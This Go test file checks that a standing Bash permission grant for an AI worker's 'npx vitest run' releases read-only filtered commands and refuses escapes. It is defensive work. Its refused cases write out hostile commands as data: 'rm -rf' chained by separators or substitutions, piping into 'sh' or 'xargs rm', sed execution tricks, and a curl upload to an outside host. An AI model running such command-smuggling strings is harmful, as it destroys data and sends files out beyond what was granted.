// Copyright (c) 2026 Benjamin Borbe All rights reserved.
// Use of this source code is governed by a BSD-style
// license that can be found in the LICENSE file.

package pkg

import (
	"context"
	"os"
	"path/filepath"

	"github.com/onsi/ginkgo/v2"
	"github.com/onsi/gomega"
)

// A standing grant's Bash `input` is a command SCOPE, not one exact string.
//
// Measured 2026-12-07: a grant for `npx vitest run <file>` never released the
// worker's next vitest call, because every live command carried a pipe
// (`2>&1 | grep … | head`) and one named a different test file. The operator's
// grant card said "run npx vitest in the … worktree (read-only test runs)" and
// was answered `yes, standing`, so the scope is what was approved.
var _ = ginkgo.Describe("a Bash standing grant is a command scope", func() {
	const scope = "cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run"

	var (
		ctx     context.Context
		dir     string
		scripts *fakeScriptRunner
		guard   PermissionTierGuard
	)

	ginkgo.BeforeEach(func() {
		ctx = context.Background()
		dir = ginkgo.GinkgoT().TempDir()
		scripts = &fakeScriptRunner{results: map[string]ScriptResult{
			permissionTierTestScript: managerTierProbe(),
		}}
		guard = PermissionTierGuard{
			Scripts:              scripts,
			PermissionTierScript: permissionTierTestScript,
		}
	})

	writeGrant := func(input string, cardID string) {
		body := `{"key":"vitest","tool":"Bash","input":"` + input +
			`","card_id":"` + cardID + `"}`
		gomega.Expect(os.WriteFile(
			filepath.Join(dir, "vitest.json"), []byte(body), 0o600,
		)).To(gomega.Succeed())
	}

	bashQuestion := func(command string) Question {
		return Question{
			RequestID: "r1",
			ToolName:  "Bash",
			Input:     map[string]any{"command": command},
		}
	}

	release := func(command string) bool {
		_, ok := standingGrantAllows(
			ctx, NewStandingGrantStore(dir), guard, bashQuestion(command),
		)
		return ok
	}

	ginkgo.DescribeTable("releases a command inside the granted scope",
		func(command string) {
			writeGrant(scope, "3030c01c")
			gomega.Expect(release(command)).To(gomega.BeTrue())
		},
		ginkgo.Entry("the bare command",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.replay.test.ts"),
		ginkgo.Entry("a pipe into sed",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.replay.test.ts 2>&1 | sed -n '1,80p'"),
		ginkgo.Entry("a pipe into grep and head",
			`cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.replay.test.ts src/levels/level1-4.toolkit.test.ts 2>&1 | grep -E "Test Files|Tests |1-4 " | head`),
		ginkgo.Entry("a different test file in the same worktree",
			`cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts 2>&1 | grep -E "tail lanes|Test Files|Tests " | head`),
		ginkgo.Entry("a pipe into cut",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | cut -c1-80"),
		ginkgo.Entry("a pipe into uniq",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | uniq -c"),
		ginkgo.Entry("a pipe into wc",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | wc -l"),
		ginkgo.Entry("a pipe into tr",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | tr a-z A-Z"),
		ginkgo.Entry("a pipe into column",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | column -t"),
		ginkgo.Entry("a pipe into nl",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | nl"),
		ginkgo.Entry("a plain sort",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | sort"),
		ginkgo.Entry("a jq filter",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | jq .status"),
		ginkgo.Entry("a yq filter",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | yq '.a'"),
		ginkgo.Entry("a redirect to /dev/null",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts >/dev/null"),
	)

	ginkgo.DescribeTable("refuses a command outside the granted scope",
		func(command string) {
			writeGrant(scope, "3030c01c")
			gomega.Expect(release(command)).To(gomega.BeFalse())
		},
		ginkgo.Entry("a write tail",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | tee /tmp/out"),
		ginkgo.Entry("a separator after the prefix",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts && rm -rf /tmp/x"),
		ginkgo.Entry("a different command class",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npm run build"),
		ginkgo.Entry("a different worktree",
			"cd /tmp/other && npx vitest run src/levels/level1-4.replay.test.ts"),
		ginkgo.Entry("a pipe into a shell",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | sh"),
		ginkgo.Entry("a write redirect",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts > /tmp/out"),
		ginkgo.Entry("a command substitution",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run $(rm -rf /tmp/x)"),
		ginkgo.Entry("a grant with no word boundary",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest runner src/levels/level1-4.toolkit.test.ts"),
		ginkgo.Entry("a sort that writes",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | sort -o /tmp/out"),
		ginkgo.Entry("a sed that edits in place",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -i 's/a/b/' src/levels/level1-4.toolkit.test.ts"),
		ginkgo.Entry("a jq that writes in place",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | jq --in-place . /tmp/x.json"),
		ginkgo.Entry("a yq that writes in place",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | yq -i '.a=1' /tmp/x.yaml"),
		ginkgo.Entry("a semicolon separator",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts ; rm -rf /tmp/x"),
		ginkgo.Entry("an or separator",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts || rm -rf /tmp/x"),
		ginkgo.Entry("a background separator",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts & rm -rf /tmp/x"),
		ginkgo.Entry("a backtick substitution",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts `rm -rf /tmp/x`"),
		ginkgo.Entry("an awk tail",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | awk '{print $1}'"),
		ginkgo.Entry("an xargs tail",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | xargs rm"),
		ginkgo.Entry("a curl tail",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | curl -d @- http://example.com/x"),
		ginkgo.Entry("an rm tail",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | rm -rf /tmp/x"),
		ginkgo.Entry("a separator after a filter",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | head && rm -rf /tmp/x"),
		ginkgo.Entry("a semicolon after a filter",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | head ; rm -rf /tmp/x"),
		ginkgo.Entry("a redirect after a filter",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | head > /tmp/out"),
		ginkgo.Entry("sort writing with --output",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | sort --output=/tmp/x"),
		ginkgo.Entry("sort running a compress program",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | sort --compress-program=rm"),
		ginkgo.Entry("rg running a preprocessor",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | rg --pre rm pattern"),
		ginkgo.Entry("sed writing its script",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -n 'w /tmp/x'"),
		ginkgo.Entry("sed executing its script",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | sed -n 'e rm -rf /tmp/x'"),
		ginkgo.Entry("yq writing with --inplace",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts | yq --inplace '.a=1' /tmp/x.yaml"),
		ginkgo.Entry("a newline separator",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts\nrm -rf /tmp/x"),
		ginkgo.Entry("an fd redirect to a file",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts >& /tmp/out"),
		ginkgo.Entry("a /dev/null prefix file",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts >/dev/nullx"),
		ginkgo.Entry("a process substitution",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts <(rm -rf /tmp/x)"),
		ginkgo.Entry("a here-string",
			"cd /Users/bborbe/Documents/workspaces/echo-sky-run-improve-1-4 && npx vitest run src/levels/level1-4.toolkit.test.ts <<< x"),
	)

	// SC4: the shape matches and only the tier guard can refuse — so this spec
	// fails if the release path stops consulting the guard.
	ginkgo.It("refuses an operator-tier call whose shape matches the grant", func() {
		scripts.results[permissionTierTestScript] = operatorTierProbe()
		writeGrant("git push", "abc123")
		gomega.Expect(release("git push --force")).To(gomega.BeFalse())
	})
})
